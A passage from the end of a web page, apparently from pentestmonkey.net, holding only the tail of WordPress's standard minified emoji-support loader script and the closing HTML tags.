e)r.supports[n]=e[n],r.supports.everything=r.supports.everything&&r.supports[n],"flag"!==n&&(r.supports.everythingExceptFlag=r.supports.everythingExceptFlag&&r.supports[n]);var t;r.supports.everythingExceptFlag=r.supports.everythingExceptFlag&&!r.supports.flag,r.supports.everything||((t=r.source||{}).concatemoji?a(t.concatemoji):t.wpemoji&&t.twemoji&&(a(t.twemoji),a(t.wpemoji)))});
//# sourceURL=https://pentestmonkey.net/wp-includes/js/wp-emoji-loader.min.js
</script>
</body>
</html>
